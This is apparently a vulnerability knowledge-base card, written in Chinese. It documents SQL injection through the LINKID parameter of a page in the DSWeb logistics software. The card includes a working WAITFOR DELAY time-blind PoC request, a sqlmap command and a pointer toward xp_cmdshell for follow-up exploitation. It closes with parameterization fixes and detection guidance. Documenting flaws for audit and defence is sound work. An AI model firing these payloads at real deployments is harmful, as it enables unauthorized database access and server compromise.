---
id: web-generic-sqli-dongsheng-companyssysdeptgridsource-linkid-concat
title: 东胜物流 CompanysSysDeptGridSource.aspx LINKID 参数直拼 MSSQL：read=exist 下 WAITFOR 时间盲注，延迟来自前置查询而非展示的 GetCells SQL
type: scenario
domain: web
path: web/generic/sqli
technique: dotnet-webforms-linkid-concat-mssql-time-blind
tags:
- web
- sqli
- dotnet
- aspnet
- webforms
- mssql
- time-blind
- string-concat
- code-audit
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1148
  verified_at: '2026-12-13T11:10:40+08:00'
  notes: 已对照原文与5张图核对：LINKID 直拼与 read=exist 分支响应 -3、5030ms 延迟一致，sqlmap 识别 error/stacked/time-based；与既有东胜多入口卡为同产品不同端点的补充场景，保留并双向关联
url: /docs/web/generic/sqli/web-generic-sqli-dongsheng-companyssysdeptgridsource-linkid-concat/
draft: false
kb_aliases:
- CompanysSysDeptGridSource
- LINKID 注入
- sys_dept 查询注入
- 物流软件 SQL 注入
- WAITFOR DELAY 时间盲注验证
- read=exist 分支注入
---

## 一句话结论

东胜物流（DSWeb）的 WebForms 页 `Shipping/CompanysSysDeptGridSource.aspx` 在 `Page_Load` 把 `Request.QueryString["LINKID"]` 原样赋给 `strLINKID`，后者被拼进 `sys_dept` 查询的 `WHERE LINKID = '<值>'` 单引号上下文；`read=exist&LINKID=';WAITFOR DELAY '0:0:5'--` 实测 5 秒延迟（sqlmap 识别 error-based/stacked/time-based）。注意该分支下正文高亮的 `GetCells` 查询实际被跳过（响应体 `-3`），延迟来自同一参数的前置查询 `GetSysDeptByLINKIDAndType(strLINKID)`——审计时必须跟踪参数的所有使用点。

## 原理

- **参数来源**：`Page_Load` 中 `if (base.Request.QueryString["LINKID"] != null) { this.strLINKID = base.Request.QueryString["LINKID"].ToString(); }`，全程没有格式校验或转义。
- **两处使用同一参数**：`GetCells()` 先执行 `sysDeptDA.GetSysDeptByLINKIDAndType(this.strLINKID)`（按 LINKID 查部门实体），随后在 `sysDeptEntity != null && read != "exist"` 分支里把 `strLINKID` 拼进
  `"... FROM sys_dept WHERE LINKID = '" + this.strLINKID + "' ORDER BY DEPTNO ASC"`
  再交给 `GetExcuteSql` 执行；两处都把参数当 SQL 语法而不是数据。
- **read=exist 分支的真实执行路径**：该分支下如果实体存在则直接返回 `"1"`，不存在则落到末尾返回 `"-3"`，高亮的 `GetCells` 拼接查询不会执行。但攻击载荷里的单引号与注释使前置查询查不到任何行（实体为 null），`WAITFOR DELAY` 仍在前置查询内部执行完毕——所以响应体为 `-3` 的同时出现约 5 秒延迟。这说明可达的注入点是 `GetSysDeptByLINKIDAndType` 内部的拼接查询，而不是文章高亮的那条 `GetCells` SQL。
- **为什么延迟能证明注入**：MSSQL 的 `WAITFOR DELAY '0:0:5'` 在注入语句作为子句执行时会让查询整体挂起 5 秒；同一请求去掉载荷后响应为毫秒级，时间差即为盲注信号。sqlmap 对 `LINKID` 参数同时识别出 error-based、stacked queries 与 time-based blind，说明单引号闭合与语句堆叠都成立。
- **根因**：WebForms 页面把 QueryString 直接字符串拼接进 `CommandType.Text` 查询，全程没有 `SqlParameter`；`--` 注释掉 `ORDER BY` 之后语法完整，`;` 可堆叠第二条语句。

## 触发条件

- 目标部署 DSWeb（东胜物流）系列应用，`Shipping/CompanysSysDeptGridSource.aspx` 对外可达；
- `LINKID` 参数未在入口做白名单/转义；
- 数据库为 SQL Server（`sys_dept`、`WAITFOR DELAY`、堆叠语句语法均按 MSSQL）；
- 仅用于授权测试/应急验证。

## 利用步骤

1. 正常请求页面，记录 `read=exist` 的基线响应时间与响应体（实体不存在时为 `-3`）。
2. 发送时间盲注 POC：`GET /Shipping/CompanysSysDeptGridSource.aspx?read=exist&showcount=10&LINKID=%27;WAITFOR%20DELAY%20%270:0:5%27--`，对比响应时间是否稳定增加约 5 秒。
3. 用 sqlmap 指定 `-p LINKID` 自动跑 error-based/stacked/time-based，或手工构造布尔/时间条件逐位取数。
4. 取得数据库权限后按 MSSQL 常规手法继续（读数据、判断 `xp_cmdshell` 可用性等），注意控制堆叠语句对业务的影响。
5. 审计侧同步验证：对 `strLINKID` 的每个使用点（包括前置 `GetSysDeptByLINKIDAndType`）逐一测试，避免只修复高亮的拼接语句而漏掉实际可达的查询。

## PoC

```http
GET /Shipping/CompanysSysDeptGridSource.aspx?read=exist&showcount=10&LINKID=%27;WAITFOR%20DELAY%20%270:0:5%27-- HTTP/1.1
Host: <target>
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
```

响应应出现约 5000 ms 延迟（响应体可为 `-3`）。

```bash
sqlmap -u "http://<target>/Shipping/CompanysSysDeptGridSource.aspx?read=exist&showcount=10&LINKID=1" \
  -p LINKID --dbms=mssql --batch
```

## 变体与关联

- 同产品另有三处同模式注入（`MsBaseInfo/GetUserModuleEnable` 的 `modulename`、`GetFeeOpRang` 的 `optype`、`AttributeAdapter.aspx` 的 `attrid`），见 [[web-generic-sqli-dongsheng-logistics-multi-entry-concat]]；本卡是其外的第四个入口 `LINKID`，可视为该多入口卡片的补充端点。
- 变体：`read` 取 `exist` 以外的值时，若实体存在会进入 `GetCells` 的高亮拼接查询，同一参数在该分支同样可注入；实际审计中应把 `read`/`showcount`/`gid` 等参数也纳入测试面。
- 关联：ASP.NET WebForms 把 QueryString 拼进 WHERE 的通用模式见 [[web-generic-sqli-aspnet-webforms-report-txtwhere-mssql]]；MSSQL 时间盲注与堆叠语句的后续利用见 [[web-generic-sqli-asmx-soap-param-sqlmap-os-shell]]。

## 检测与防御

- **修复**：所有查询改用 `SqlParameter` 参数化；`LINKID` 若为 GUID/编号，入口处做严格格式校验（如 `Guid.TryParse`）。
- **检测**：Web 日志中出现 `WAITFOR`、`;--`、超长单引号参数的 aspx 请求；同一 URL 反复出现 5 秒级固定延迟；sqlmap 默认 UA 与高频探测。
- **加固**：数据库账号最小权限、禁用不必要的堆叠语句与 `xp_cmdshell`；WAF 拦截 `WAITFOR`/`DELAY` 关键字（仅作补充，不能替代参数化）。
